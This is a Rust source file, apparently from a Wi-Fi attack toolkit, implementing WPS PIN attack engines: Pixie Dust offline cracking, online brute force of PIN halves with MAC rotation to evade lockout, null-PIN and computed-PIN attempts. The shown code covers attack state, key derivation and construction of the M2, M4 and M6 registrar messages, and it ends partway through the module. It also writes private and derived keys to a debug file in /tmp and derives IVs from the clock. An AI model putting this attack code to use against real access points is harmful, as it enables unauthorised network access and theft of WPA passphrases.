//! WPS attack engines — Pixie Dust + Brute Force + Null PIN.
//!
//! Three attack modes targeting WPS PIN authentication:
//!
//! **Pixie Dust** (offline, seconds):
//!   1. Auth + Assoc with WPS IE → EAP Identity → WSC_Start
//!   2. Send M1, receive M2 → derive keys from DH exchange
//!   3. Send M3, receive M4 → extract R-Hash1/R-Hash2 + decrypt R-S1
//!   4. Offline crack: brute force PIN halves against R-Hash using known R-S1
//!   5. If R-S1 is weak (zero, predictable), PIN found in <10 seconds
//!
//! **Brute Force** (online, 11,000 attempts max):
//!   WPS PIN validation design flaw: first 4 digits (10K) validated separately
//!   from last 3+checksum (1K). Total: 11,000 instead of 100,000,000.
//!   Phase 1: iterate half1 (0000-9999) — M1→M2→M3→M4→M5, NACK = wrong
//!   Phase 2: iterate half2 (000-999+chk) — full M1→M8, extract PSK
//!   Features: lockout detection, MAC rotation, resume from PIN
//!
//! **Null PIN** (online, single attempt):
//!   Try PIN "00000000" — some misconfigured routers accept it.
//!
//! Architecture (SharedAdapter):
//!   The attack locks the channel to the target AP's channel. Uses the same
//!   auth/assoc/EAP exchange pattern as the C implementation. Each PIN attempt
//!   requires a full auth→assoc→EAP cycle with the AP.
//!
//! Ported from `wifi-map/libwifikit/attacks/attack_wps.c` (2,415 lines).

use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, Instant};

use crate::adapter::SharedAdapter;
use crate::attacks::next_attack_id;
use crate::core::{EventRing, MacAddress, TxOptions};
use crate::core::chip::ChipCaps;
use crate::store::Ap;
use crate::store::update::{
    AttackId, AttackType, AttackPhase, AttackEventKind, AttackResult, StoreUpdate,
};
use crate::protocol::frames;
use crate::protocol::ieee80211::{self, fc, fc_flags, ReasonCode, StatusCode};
use crate::protocol::wps::*;

// ═══════════════════════════════════════════════════════════════════════════════
//  WPS Attack Type
// ═══════════════════════════════════════════════════════════════════════════════

/// The 3 WPS attack modes.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum WpsAttackType {
    /// Pixie Dust — single exchange, offline crack. Fastest when vulnerable.
    PixieDust,
    /// Brute Force — iterate PIN halves online. 11,000 attempts max.
    BruteForce,
    /// Null PIN — try "00000000". Single attempt.
    NullPin,
    /// Computed PIN — try vendor-specific PIN generation algorithms.
    ComputedPin,
    /// Enrollee-role offline PIN attack (AP Registrar, R-Hash1/R-Hash2).
    OfflinePin,
    /// Auto — smart chain: ComputedPin → PixieDust → NullPin.
    Auto,
}

impl WpsAttackType {
    pub fn name(&self) -> &'static str {
        match self {
            Self::PixieDust => "Pixie Dust",
            Self::BruteForce => "Brute Force",
            Self::NullPin => "Null PIN",
            Self::ComputedPin => "Computed PIN",
            Self::OfflinePin => "Enrollee Offline PIN",
            Self::Auto => "Auto",
        }
    }

    pub fn short_name(&self) -> &'static str {
        match self {
            Self::PixieDust => "pixie",
            Self::BruteForce => "brute",
            Self::NullPin => "null-pin",
            Self::ComputedPin => "pins",
            Self::OfflinePin => "enrollee",
            Self::Auto => "auto",
        }
    }
}

impl std::fmt::Display for WpsAttackType {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.name())
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  WPS Parameters
// ═══════════════════════════════════════════════════════════════════════════════

/// Configuration for the WPS attack.
///
/// Targets come from the scanner's Ap struct passed to start(), NOT from here.
/// This struct holds only behavior configuration: attack type, timing, limits.
#[allow(dead_code)]
#[derive(Debug, Clone)]
pub struct WpsParams {
    // === Attack type ===
    /// Which WPS attack to run.
    pub attack_type: WpsAttackType,
    /// Explicit single PIN to test end-to-end (overrides attack_type when set).
    pub single_pin: Option<String>,

    // === Timing ===
    /// Timeout waiting for each EAP message from AP. Default: 5000ms.
    pub eap_timeout: Duration,
    /// Delay between PIN attempts (brute force). Default: 1500ms.
    pub delay_between_attempts: Duration,
    /// Delay after lockout detection. Default: 60s.
    pub lockout_delay: Duration,
    /// Wait after channel lock for PLL/AGC stabilization. Default: 50ms.
    pub channel_settle: Duration,
    /// Auth retry delay. Default: 100ms.
    pub auth_retry_delay: Duration,

    // === Limits ===
    /// Max auth retries per exchange. Default: 3.
    pub auth_retries: u32,
    /// Max assoc retries per exchange. Default: 3.
    pub assoc_retries: u32,
    /// Max PIN attempts for brute force (0 = 11,000). Default: 0.
    pub max_attempts: u32,

    // === Behavior ===
    /// Send disassociation after each exchange. Default: true.
    pub disassoc_after: bool,
    /// Rotate MAC between attempts to evade lockout. Default: false.
    pub rotate_mac: bool,
    /// Starting PIN for brute force resume. Default: None (start from 0).
    pub start_pin: Option<String>,

    // === Device identity (for M1 stealth — mimic real WPS client) ===
    /// Device name sent in M1. Default: "WPS Client".
    pub device_name: String,
    /// Manufacturer sent in M1. Default: "Broadcom".
    pub manufacturer: String,
    /// Model name sent in M1. Default: "BCM4352".
    pub model_name: String,

    // === RX ===
    /// RX poll timeout for frame reception. Default: 200ms.
    pub rx_poll_timeout: Duration,

    // === Multi-target ===
    /// Delay between consecutive targets in multi-target mode.
    /// Gives the USB adapter breathing room. Default: 500ms.
    pub inter_target_delay: Duration,
}

impl Default for WpsParams {
    fn default() -> Self {
        Self {
            attack_type: WpsAttackType::PixieDust,
            single_pin: None,
            eap_timeout: Duration::from_millis(5000),
            delay_between_attempts: Duration::from_millis(1500),
            lockout_delay: Duration::from_secs(60),
            channel_settle: Duration::from_millis(50),
            auth_retry_delay: Duration::from_millis(100),
            auth_retries: 3,
            assoc_retries: 3,
            max_attempts: 0,
            disassoc_after: true,
            rotate_mac: false,
            start_pin: None,
            device_name: "WPS Client".to_string(),
            manufacturer: "Broadcom".to_string(),
            model_name: "BCM4352".to_string(),
            rx_poll_timeout: Duration::from_millis(200),
            inter_target_delay: Duration::from_millis(500),
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  WPS Attack Phase
// ═══════════════════════════════════════════════════════════════════════════════

/// Current phase of the WPS attack.
///
/// As REGISTRAR: we receive M1/M3/M5/M7, send M2/M4/M6, then NACK.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum WpsPhase {
    /// Not started.
    Idle,
    /// Generating DH keypair (expensive 1536-bit modexp).
    KeyGeneration,
    /// Authenticating with AP (Open System).
    Authenticating,
    /// Associating with WPS IE.
    Associating,
    /// EAP Identity exchange.
    EapIdentity,
    /// Waiting for WSC_Start from AP.
    WscStart,
    /// Received M1 from AP (enrollee nonce + PKe + device info).
    M1Received,
    /// Sent our M2 (registrar nonce + PKr), deriving keys.
    M2Sent,
    /// Received M3 from AP (E-Hash1, E-Hash2).
    M3Received,
    /// Sent our M4 (R-Hash1, R-Hash2, encrypted R-S1).
    M4Sent,
    /// Running Pixie Dust offline crack.
    PixieCracking,
    /// Received M5 from AP (encrypted E-S1 — first half correct!).
    M5Received,
    /// Sent our M6 (encrypted R-S2).
    M6Sent,
    /// Received M7 from AP (encrypted E-S2 + credentials!).
    M7Received,
    /// Brute force Phase 1: iterating first 4 digits.
    BruteForcePhase1,
    /// Brute force Phase 2: iterating last 3+checksum digits.
    BruteForcePhase2,
    /// Waiting during lockout delay.
    LockoutWait,
    /// Trying Null PIN (00000000).
    NullPin,
    /// Attack completed.
    Done,
}

impl WpsPhase {
    /// Short label for results table display (e.g. "M3", "AUTH", "EAP").
    pub fn short_label(&self) -> &'static str {
        match self {
            Self::Idle => "-",
            Self::KeyGeneration => "DH",
            Self::Authenticating => "AUTH",
            Self::Associating => "ASSOC",
            Self::EapIdentity | Self::WscStart => "EAP",
            Self::M1Received => "M1",
            Self::M2Sent => "M2",
            Self::M3Received => "M3",
            Self::M4Sent => "M4",
            Self::M5Received => "M5",
            Self::M6Sent => "M6",
            Self::M7Received => "M7",
            Self::PixieCracking => "PIXIE",
            Self::BruteForcePhase1 => "BF/1",
            Self::BruteForcePhase2 => "BF/2",
            Self::LockoutWait => "LOCK",
            Self::NullPin => "NULL",
            Self::Done => "DONE",
        }
    }
}

impl WpsPhase {
    /// Convert to the normalized AttackPhase for delta emission.
    fn to_attack_phase(&self) -> AttackPhase {
        match self {
            Self::Idle => AttackPhase { label: "Idle", is_active: false, is_terminal: false },
            Self::KeyGeneration => AttackPhase { label: "KeyGeneration", is_active: true, is_terminal: false },
            Self::Authenticating => AttackPhase { label: "Authenticating", is_active: true, is_terminal: false },
            Self::Associating => AttackPhase { label: "Associating", is_active: true, is_terminal: false },
            Self::EapIdentity => AttackPhase { label: "EapIdentity", is_active: true, is_terminal: false },
            Self::WscStart => AttackPhase { label: "WscStart", is_active: true, is_terminal: false },
            Self::M1Received => AttackPhase { label: "M1Received", is_active: true, is_terminal: false },
            Self::M2Sent => AttackPhase { label: "M2Sent", is_active: true, is_terminal: false },
            Self::M3Received => AttackPhase { label: "M3Received", is_active: true, is_terminal: false },
            Self::M4Sent => AttackPhase { label: "M4Sent", is_active: true, is_terminal: false },
            Self::PixieCracking => AttackPhase { label: "PixieCracking", is_active: true, is_terminal: false },
            Self::M5Received => AttackPhase { label: "M5Received", is_active: true, is_terminal: false },
            Self::M6Sent => AttackPhase { label: "M6Sent", is_active: true, is_terminal: false },
            Self::M7Received => AttackPhase { label: "M7Received", is_active: true, is_terminal: false },
            Self::BruteForcePhase1 => AttackPhase { label: "BruteForcePhase1", is_active: true, is_terminal: false },
            Self::BruteForcePhase2 => AttackPhase { label: "BruteForcePhase2", is_active: true, is_terminal: false },
            Self::LockoutWait => AttackPhase { label: "LockoutWait", is_active: true, is_terminal: false },
            Self::NullPin => AttackPhase { label: "NullPin", is_active: true, is_terminal: false },
            Self::Done => AttackPhase { label: "Done", is_active: false, is_terminal: true },
        }
    }
}

impl Default for WpsPhase {
    fn default() -> Self {
        Self::Idle
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  WPS Attack Status
// ═══════════════════════════════════════════════════════════════════════════════

/// Outcome of the WPS attack.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum WpsStatus {
    /// Attack still in progress.
    InProgress,
    /// PIN found + credentials extracted.
    Success,
    /// Pixie Dust data collected but couldn't crack offline.
    /// Data can be exported for external pixiewps tool.
    PixieDataOnly,
    PinFoundNoPsk,
    /// PIN wrong (brute force exhausted or single attempt failed).
    PinWrong,
    /// AP locked out (too many attempts).
    Locked,
    /// Auth failed — AP didn't respond or rejected.
    AuthFailed,
    /// Assoc failed.
    AssocFailed,
    /// EAP exchange failed (timeout, unexpected message).
    EapFailed,
    /// M1 not received from AP.
    M1Failed,
    /// M3 not received from AP (E-Hash exchange failed).
    M3Failed,
    /// Attack stopped by user.
    Stopped,
    /// Generic error.
    Error,
}

impl Default for WpsStatus {
    fn default() -> Self {
        Self::InProgress
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  WPS Attack Info — real-time state snapshot
// ═══════════════════════════════════════════════════════════════════════════════

/// Tracks a completed or in-progress sub-attack for live view rendering.
#[derive(Debug, Clone)]
pub struct SubAttackInfo {
    /// Sub-attack name: "Computed PINs", "Pixie Dust", "Null PIN", "Brute Force"
    pub name: String,
    /// Status: InProgress, Success, or a failure variant.
    pub status: WpsStatus,
    /// Short detail string: "no candidates", "timeout at M3", "rejected at M4", etc.
    pub detail: String,
    /// Duration of this sub-attack.
    pub elapsed: Duration,
    /// Whether this sub-attack is currently active (has spinner).
    pub active: bool,
}

/// Real-time info snapshot for the CLI to render.
#[allow(dead_code)]
#[derive(Debug, Clone)]
pub struct WpsInfo {
    // === State ===
    pub phase: WpsPhase,
    pub running: bool,
    pub attack_type: WpsAttackType,
    pub status: WpsStatus,

    // === Current Target ===
    pub bssid: MacAddress,
    pub ssid: String,
    pub channel: u8,
    pub rssi: i8,
    pub vendor: String,
    pub wifi_gen: String,
    pub wps_version: u8,
    pub wps_device_name: String,

    // === Multi-target progress ===
    pub target_index: u32,
    pub target_total: u32,

    // === Per-target progress (brute force) ===
    pub current_pin: String,
    pub attempts: u32,
    pub attempts_half1: u32,
    pub attempts_half2: u32,
    pub half1_found: bool,
    pub half1_pin: String,

    // === AP Device Info (from M2) ===
    pub ap_manufacturer: String,
    pub ap_model_name: String,
    pub ap_model_number: String,
    pub ap_serial_number: String,
    pub ap_device_name: String,

    // === Sub-attack tracking (for live active zone rendering) ===
    pub sub_attacks: Vec<SubAttackInfo>,

    // === Live activity detail (what we're doing right now) ===
    pub detail: String,
    /// When the current wait started (for timeout progress bar).
    pub wait_started: Instant,
    /// Total timeout duration for the current wait (None = no progress bar).
    pub wait_timeout: Option<Duration>,

    // === Results ===
    pub pin_found: Option<String>,
    pub psk_found: Option<String>,
    pub has_pixie_data: bool,
    pub results: Vec<WpsResult>,
    pub results_count: u32,
    pub success_count: u32,

    // === Counters ===
    pub frames_sent: u64,
    pub frames_received: u64,
    pub lockouts_detected: u32,

    // === TX Feedback ===
    pub tx_feedback: crate::core::TxFeedbackSnapshot,

    // === Timing ===
    pub start_time: Instant,
    pub elapsed: Duration,
    pub frames_per_sec: f64,

    // === Final result ===
    pub final_result: Option<WpsFinalResult>,
}

/// Per-target result for multi-target mode.
#[derive(Debug, Clone)]
pub struct WpsResult {
    /// Target BSSID — used by CLI result display
    pub bssid: MacAddress,
    pub ssid: String,
    pub channel: u8,
    pub status: WpsStatus,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub attempts: u32,
    pub elapsed: Duration,
    /// AP manufacturer from M1 device info (empty if M1 never reached).
    pub manufacturer: String,
    /// AP model name from M1 device info.
    pub model: String,
    /// AP device name from M1 device info.
    pub device_name: String,
    /// Highest WPS phase reached before completion/failure.
    pub max_phase: WpsPhase,
    pub detail: String,
}

/// Aggregate result after all targets have been processed.
#[allow(dead_code)]
#[derive(Debug, Clone, Default)]
pub struct WpsFinalResult {
    pub results: Vec<WpsResult>,
    pub total_attempts: u32,
    pub pins_found: u32,
    pub elapsed: Duration,
}

impl Default for WpsInfo {
    fn default() -> Self {
        Self {
            phase: WpsPhase::Idle,
            running: false,
            attack_type: WpsAttackType::PixieDust,
            status: WpsStatus::InProgress,
            bssid: MacAddress::ZERO,
            ssid: String::new(),
            channel: 0,
            rssi: 0,
            vendor: String::new(),
            wifi_gen: String::new(),
            wps_version: 0,
            wps_device_name: String::new(),
            target_index: 0,
            target_total: 0,
            current_pin: String::new(),
            attempts: 0,
            attempts_half1: 0,
            attempts_half2: 0,
            half1_found: false,
            half1_pin: String::new(),
            ap_manufacturer: String::new(),
            ap_model_name: String::new(),
            ap_model_number: String::new(),
            ap_serial_number: String::new(),
            ap_device_name: String::new(),
            sub_attacks: Vec::new(),
            detail: String::new(),
            wait_started: Instant::now(),
            wait_timeout: None,
            pin_found: None,
            psk_found: None,
            has_pixie_data: false,
            results: Vec::new(),
            results_count: 0,
            success_count: 0,
            frames_sent: 0,
            frames_received: 0,
            lockouts_detected: 0,
            tx_feedback: Default::default(),
            start_time: Instant::now(),
            elapsed: Duration::ZERO,
            frames_per_sec: 0.0,
            final_result: None,
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  WPS Attack Events — discrete things that happened
// ═══════════════════════════════════════════════════════════════════════════════

/// Discrete event fired during the WPS attack.
#[allow(dead_code)]
#[derive(Debug, Clone)]
pub struct WpsEvent {
    pub seq: u64,
    pub timestamp: Duration,
    pub kind: WpsEventKind,
}

#[allow(dead_code)]
#[derive(Debug, Clone)]
pub enum WpsEventKind {
    /// New target started (multi-target mode).
    TargetStarted { bssid: MacAddress, ssid: String, channel: u8, index: u32, total: u32 },
    /// Target complete (multi-target mode).
    TargetComplete { bssid: MacAddress, ssid: String, status: WpsStatus, elapsed_ms: u64 },
    /// DH keypair generated (1536-bit modexp complete).
    KeyGenerated { elapsed_ms: u64 },
    /// Channel locked.
    ChannelLocked { channel: u8 },
    /// Authentication succeeded.
    AuthSuccess { bssid: MacAddress },
    /// Authentication failed.
    AuthFailed { bssid: MacAddress, attempt: u32 },
    /// Association succeeded.
    AssocSuccess { bssid: MacAddress },
    /// Association failed.
    AssocFailed { bssid: MacAddress, attempt: u32 },
    /// EAP Identity sent.
    EapIdentitySent,
    /// WSC_Start received from AP.
    WscStartReceived,
    /// WPS message sent (M1, M3, M5, M7).
    MessageSent { msg_type: WpsMessageType },
    /// WPS message received (M2, M4, M6, M8).
    MessageReceived { msg_type: WpsMessageType },
    /// Keys derived from DH exchange.
    KeysDerived,
    /// AP device info extracted from M2.
    ApDeviceInfo {
        manufacturer: String,
        model_name: String,
        model_number: String,
        serial_number: String,
        device_name: String,
    },
    /// Pixie Dust data extracted from M4.
    PixieDataExtracted { has_r_s1: bool },
    /// Pixie Dust offline crack started.
    PixieCrackStarted,
    /// Pixie Dust PIN found!
    PixieCrackSuccess { pin: String, elapsed_ms: u64 },
    /// Pixie Dust couldn't crack (data saved for export).
    PixieCrackFailed,
    /// Null PIN attempt failed.
    NullPinFailed,
    /// Brute force Phase 1 started (first 4 digits).
    BruteForcePhase1Started { total: u32 },
    /// Brute force Phase 2 started (last 3+checksum digits).
    BruteForcePhase2Started { half1: String, total: u32 },
    /// PIN attempt (brute force).
    PinAttempt { pin: String, attempt: u32 },
    /// First half correct! Moving to Phase 2.
    Half1Found { half1: String, attempts: u32 },
    /// PIN NACK — wrong PIN half.
    PinRejected { pin: String, half: u8 },
    /// Lockout detected — AP rate-limiting.
    LockoutDetected { config_error: u16, delay: Duration },
    /// Lockout wait complete.
    LockoutWaitComplete,
    /// PIN found + credentials extracted.
    PinSuccess { pin: String, psk: String },
    /// WPS Config Error received from AP.
    ConfigError { code: u16 },
    /// EAP Failure received.
    EapFailure,
    /// WSC NACK received.
    WscNackReceived { config_error: Option<u16> },
    /// Disassociation sent (cleanup).
    DisassocSent { bssid: MacAddress },
    /// Attack complete.
    AttackComplete {
        status: WpsStatus,
        elapsed: Duration,
        attempts: u32,
    },
    /// Non-fatal error.
    Error { message: String },
    // ── PIN generation events ──
    /// Computed PIN generation started.
    PinGenStarted { candidates: usize },
    /// Trying a computed PIN candidate.
    PinGenAttempt { pin: String, algo: String, attempt: usize, total: usize },
    /// Computed PIN succeeded.
    PinGenSuccess { pin: String, algo: String, psk: String },
    /// All computed PINs failed.
    PinGenFailed,
    // ── Skip events ──
    /// Current sub-attack skipped by user.
    AttackSkipped { attack_type: String },
    /// Current target skipped by user.
    TargetSkipped { idx: usize },
    // ── Enhanced Pixie Dust PRNG events ──
    /// Trying a specific PRNG recovery mode.
    PixiePrngMode { mode: String },
    /// PRNG mode successfully recovered E-S1/E-S2.
    PixiePrngRecovered { mode: String, elapsed_ms: u64 },
}

// ═══════════════════════════════════════════════════════════════════════════════
//  WPS Session — crypto state for one EAP exchange
// ═══════════════════════════════════════════════════════════════════════════════

/// Holds all the cryptographic state for one WPS EAP-WSC exchange.
///
/// We are the REGISTRAR. The AP is the ENROLLEE.
/// We receive M1/M3/M5/M7 (odd), send M2/M4/M6 (even).
#[derive(Clone)]
struct WpsSession {
    // === Our DH keys (Registrar, generated once, reused) ===
    pub privkey: Vec<u8>,    // 192 bytes (our private key)
    pub pubkey: Vec<u8>,     // 192 bytes (PKr — our Registrar public key)

    // === Per-exchange: AP's values (from M1) ===
    pub e_nonce: [u8; 16],   // AP's enrollee nonce (from M1)
    pub pke: Vec<u8>,        // AP's enrollee public key (from M1, 192 bytes)

    // === Per-exchange: Our values ===
    pub r_nonce: [u8; 16],   // our registrar nonce (fresh each exchange)

    // === Derived keys ===
    pub authkey: [u8; 32],   // AuthKey
    pub keywrapkey: [u8; 16], // KeyWrapKey
    pub emsk: [u8; 32],      // EMSK

    // === Our Registrar secrets (R-S1, R-S2 — WE generate these) ===
    pub r_s1: [u8; 16],      // R-S1 (our secret for first PIN half)
    pub r_s2: [u8; 16],      // R-S2 (our secret for second PIN half)
    pub r_hash1: [u8; 32],   // R-Hash1 = HMAC(AuthKey, R-S1 || PSK1 || PKe || PKr)
    pub r_hash2: [u8; 32],   // R-Hash2 = HMAC(AuthKey, R-S2 || PSK2 || PKe || PKr)

    // === From AP's M3 ===
    pub e_hash1: [u8; 32],   // E-Hash1 (from M3, for Pixie Dust)
    pub e_hash2: [u8; 32],   // E-Hash2 (from M3, for Pixie Dust)

    // === From AP's M5/M7 (decrypted) ===
    pub e_s1: [u8; 16],      // E-S1 (from M5 encrypted settings)
    pub has_e_s1: bool,
    pub e_s2: [u8; 16],      // E-S2 (from M7 encrypted settings)
    pub has_e_s2: bool,

    // === EAP state ===
    pub eap_id: u8,          // current EAP identifier
    pub our_mac: MacAddress,
    pub pin: String,         // current 8-digit PIN being tested
    pub has_keys: bool,      // keys derived

    // === Device info from AP's M1 ===
    pub ap_device_info: WpsDeviceInfo,

    // === Raw message bodies for authenticator chaining ===
    pub last_msg_body: Vec<u8>,  // previous message body for HMAC chain
}

impl WpsSession {
    fn new(our_mac: MacAddress, privkey: Vec<u8>, pubkey: Vec<u8>) -> Self {
        // Generate fresh random values for registrar nonce, R-S1, R-S2, UUID-R
        let mut r_nonce = [0u8; 16];
        let mut r_s1 = [0u8; 16];
        let mut r_s2 = [0u8; 16];
        let _ = getrandom::getrandom(&mut r_nonce);
        let _ = getrandom::getrandom(&mut r_s1);
        let _ = getrandom::getrandom(&mut r_s2);

        Self {
            privkey,
            pubkey,
            e_nonce: [0; 16],
            pke: Vec::new(),
            r_nonce,
            authkey: [0; 32],
            keywrapkey: [0; 16],
            emsk: [0; 32],
            r_s1,
            r_s2,
            r_hash1: [0; 32],
            r_hash2: [0; 32],
            e_hash1: [0; 32],
            e_hash2: [0; 32],
            e_s1: [0; 16],
            has_e_s1: false,
            e_s2: [0; 16],
            has_e_s2: false,
            eap_id: 0,
            our_mac,
            pin: "12345670".to_string(),
            has_keys: false,
            ap_device_info: WpsDeviceInfo::default(),
            last_msg_body: Vec::new(),
        }
    }

    /// Reset per-exchange state for a new PIN attempt (keep DH keys).
    fn reset_for_new_attempt(&mut self) {
        // Fresh registrar nonce and secrets using OS CSPRNG
        let _ = getrandom::getrandom(&mut self.r_nonce);
        let _ = getrandom::getrandom(&mut self.r_s1);
        let _ = getrandom::getrandom(&mut self.r_s2);

        self.e_nonce = [0; 16];
        self.pke = Vec::new();
        self.authkey = [0; 32];
        self.keywrapkey = [0; 16];
        self.emsk = [0; 32];
        self.r_hash1 = [0; 32];
        self.r_hash2 = [0; 32];
        self.e_hash1 = [0; 32];
        self.e_hash2 = [0; 32];
        self.e_s1 = [0; 16];
        self.has_e_s1 = false;
        self.e_s2 = [0; 16];
        self.has_e_s2 = false;
        self.eap_id = 0;
        self.has_keys = false;
        self.last_msg_body = Vec::new();
    }

    /// Derive keys after receiving M1 and sending M2 (DH shared secret + nonces).
    ///
    /// As Registrar: DHKey = SHA-256(PKe^privkey mod p)
    /// KDK = HMAC-SHA256(DHKey, N1 || EnrolleeMAC || N2)
    /// Note: MAC is the ENROLLEE's MAC, not ours.
    fn derive_keys(&mut self, enrollee_mac: &[u8; 6]) {
        let shared = match wps_dh_shared_secret(&self.privkey, &self.pke) {
            Some(s) => s,
            None => return,
        };
        if let Some(keys) = wps_derive_keys(
            &shared,
            &self.e_nonce,
            enrollee_mac,
            &self.r_nonce,
        ) {
            {
                use std::io::Write;
                if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open("/tmp/wps_crypto_debug.txt") {
                    let hexs = |b: &[u8]| b.iter().map(|x| format!("{:02x}", x)).collect::<String>();
                    let _ = writeln!(f, "PRIV={}\nPKR={}\nPKE={}\nENONCE={}\nRNONCE={}\nMAC={}\nSHARED={}\nAUTHKEY={}\nKEYWRAP={}",
                        hexs(&self.privkey), hexs(&self.pubkey), hexs(&self.pke), hexs(&self.e_nonce), hexs(&self.r_nonce), hexs(enrollee_mac), hexs(&shared), hexs(&keys.auth_key), hexs(&keys.key_wrap_key));
                }
            }
            self.authkey = keys.auth_key;
            self.keywrapkey = keys.key_wrap_key;
            self.emsk = keys.emsk;
            self.has_keys = true;
        }
    }

    /// Build M2 body using our session state (Registrar → Enrollee).
    /// Requires keys to be derived first (for the Authenticator).
    fn build_m2_body(&self, params: &WpsParams) -> Option<Vec<u8>> {
        // Generate UUID-R from our MAC (like reaver does)
        let mut uuid_r = [0u8; 16];
        let mac = self.our_mac.as_bytes();
        use sha2::{Sha256, Digest};
        let hash = Sha256::digest(mac);
        uuid_r.copy_from_slice(&hash[..16]);
        uuid_r[6] = (uuid_r[6] & 0x0F) | 0x40;
        uuid_r[8] = (uuid_r[8] & 0x3F) | 0x80;

        let m2_params = WpsM2Params {
            enrollee_nonce: self.e_nonce,
            registrar_nonce: self.r_nonce,
            uuid_r,
            public_key: self.pubkey.clone(),
            manufacturer: params.manufacturer.clone(),
            model_name: params.model_name.clone(),
            model_number: "1.0".to_string(),
            serial_number: "12345".to_string(),
            device_name: params.device_name.clone(),
            ..Default::default()
        };
        let mut body = build_m2(&m2_params);

        // Compute and patch Authenticator: HMAC(AuthKey, M1_body || M2_without_auth_TLV)
        // Per WPS spec: hash over M_prev || M_curr EXCLUDING the entire Authenticator TLV
        // (both header and value). Reaver/wpa_supplicant build the message without auth,
        // compute HMAC, then append. We build with placeholder then patch, so we must
        // exclude the auth TLV header (4 bytes) from the HMAC input.
        let (auth_tlv_offset, auth_val_offset) = Self::find_auth_offsets(&body)?;
        let authenticator = compute_wps_authenticator(&self.authkey, &self.last_msg_body, &body[..auth_tlv_offset])?;
        patch_authenticator_at(&mut body, auth_val_offset, &authenticator);

        Some(body)
    }

    /// Find the offsets of the Authenticator TLV within a WPS TLV body.
    /// Returns (tlv_offset, value_offset) where:
    ///   - tlv_offset: start of the TLV (type field) — used for HMAC scope
    ///   - value_offset: start of the 8-byte value — used for patching
    fn find_auth_offsets(body: &[u8]) -> Option<(usize, usize)> {
        let mut offset = 0;
        while offset + 4 <= body.len() {
            let attr_type = u16::from_be_bytes([body[offset], body[offset + 1]]);
            let length = u16::from_be_bytes([body[offset + 2], body[offset + 3]]) as usize;
            if offset + 4 + length > body.len() { return None; }
            if attr_type == attr::AUTHENTICATOR && length == 8 {
                return Some((offset, offset + 4));
            }
            offset += 4 + length;
        }
        None
    }

    /// Build M4 body: R-Hash1/R-Hash2 computed from PIN + AuthKey, encrypted R-S1.
    fn build_m4_body(&mut self) -> Option<Vec<u8>> {
        let pin_bytes = self.pin.as_bytes();
        let half1 = &pin_bytes[..4];
        let half2 = &pin_bytes[4..8];

        let psk1 = wps_hmac_sha256(&self.authkey, half1).unwrap_or([0; 32]);
        let psk2 = wps_hmac_sha256(&self.authkey, half2).unwrap_or([0; 32]);

        // R-Hash1 = HMAC-AuthKey(R-S1 || PSK1[0:16] || PKe || PKr)
        self.r_hash1 = wps_hmac_sha256_multi(
            &self.authkey,
            &[&self.r_s1, &psk1[..16], &self.pke, &self.pubkey],
        ).unwrap_or([0; 32]);
        // R-Hash2 = HMAC-AuthKey(R-S2 || PSK2[0:16] || PKe || PKr)
        self.r_hash2 = wps_hmac_sha256_multi(
            &self.authkey,
            &[&self.r_s2, &psk2[..16], &self.pke, &self.pubkey],
        ).unwrap_or([0; 32]);

        // Build encrypted settings with R-S1
        let enc_inner = build_encrypted_settings_inner(attr::R_SNONCE1, &self.r_s1, &self.authkey)?;
        let padded = pad_to_aes_block(&enc_inner);
        let iv = Self::random_iv();
        let encrypted = wps_aes_encrypt(&self.keywrapkey, &iv, &padded)?;
        let mut enc_blob = Vec::with_capacity(16 + encrypted.len());
        enc_blob.extend_from_slice(&iv);
        enc_blob.extend_from_slice(&encrypted);

        let mut body = build_m4(&self.e_nonce, &self.r_hash1, &self.r_hash2, &enc_blob);

        // Compute authenticator: HMAC(AuthKey, prev_msg || current_msg_EXCLUDING_auth_TLV)
        // Per WPS spec: exclude the entire Authenticator TLV (header + value) from HMAC input
        let (auth_tlv_offset, auth_val_offset) = Self::find_auth_offsets(&body)?;
        let authenticator = compute_wps_authenticator(&self.authkey, &self.last_msg_body, &body[..auth_tlv_offset])?;
        patch_authenticator_at(&mut body, auth_val_offset, &authenticator);

        Some(body)
    }

    /// Build M6 body: encrypted R-S2.
    fn build_m6_body(&self) -> Option<Vec<u8>> {
        let enc_inner = build_encrypted_settings_inner(attr::R_SNONCE2, &self.r_s2, &self.authkey)?;
        let padded = pad_to_aes_block(&enc_inner);
        let iv = Self::random_iv();
        let encrypted = wps_aes_encrypt(&self.keywrapkey, &iv, &padded)?;
        let mut enc_blob = Vec::with_capacity(16 + encrypted.len());
        enc_blob.extend_from_slice(&iv);
        enc_blob.extend_from_slice(&encrypted);

        let mut body = build_m6(&self.e_nonce, &enc_blob);

        let (auth_tlv_offset, auth_val_offset) = Self::find_auth_offsets(&body)?;
        let authenticator = compute_wps_authenticator(&self.authkey, &self.last_msg_body, &body[..auth_tlv_offset])?;
        patch_authenticator_at(&mut body, auth_val_offset, &authenticator);

        Some(body)
    }

    /// Generate a random 16-byte IV.
    fn random_iv() -> [u8; 16] {
        let mut iv = [0u8; 16];
        let t = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_nanos();
        for (i, b) in iv.iter_mut().enumerate() { *b = ((t >> (i * 3)) & 0xFF) as u8; }
        iv
    }

    /// Parse M1 from AP (Enrollee): extract enrollee nonce, PKe, device info.
    fn parse_m1(&mut self, wps_body: &[u8]) -> bool {
        let msg = match parse_wps_message(wps_body) {
            Some(m) if m.msg_type == WpsMessageType::M1 => m,
            _ => return false,
        };

        if let Some(en) = msg.enrollee_nonce {
            self.e_nonce = en;
        } else {
            return false;
        }

        if let Some(pk) = &msg.public_key {
            if pk.len() == DH_PUBLIC_KEY_LEN {
                self.pke = pk.clone();
            } else {
                return false;
            }
        } else {
            return false;
        }

        self.ap_device_info = msg.device_info;
        self.last_msg_body = wps_body.to_vec();
        true
    }

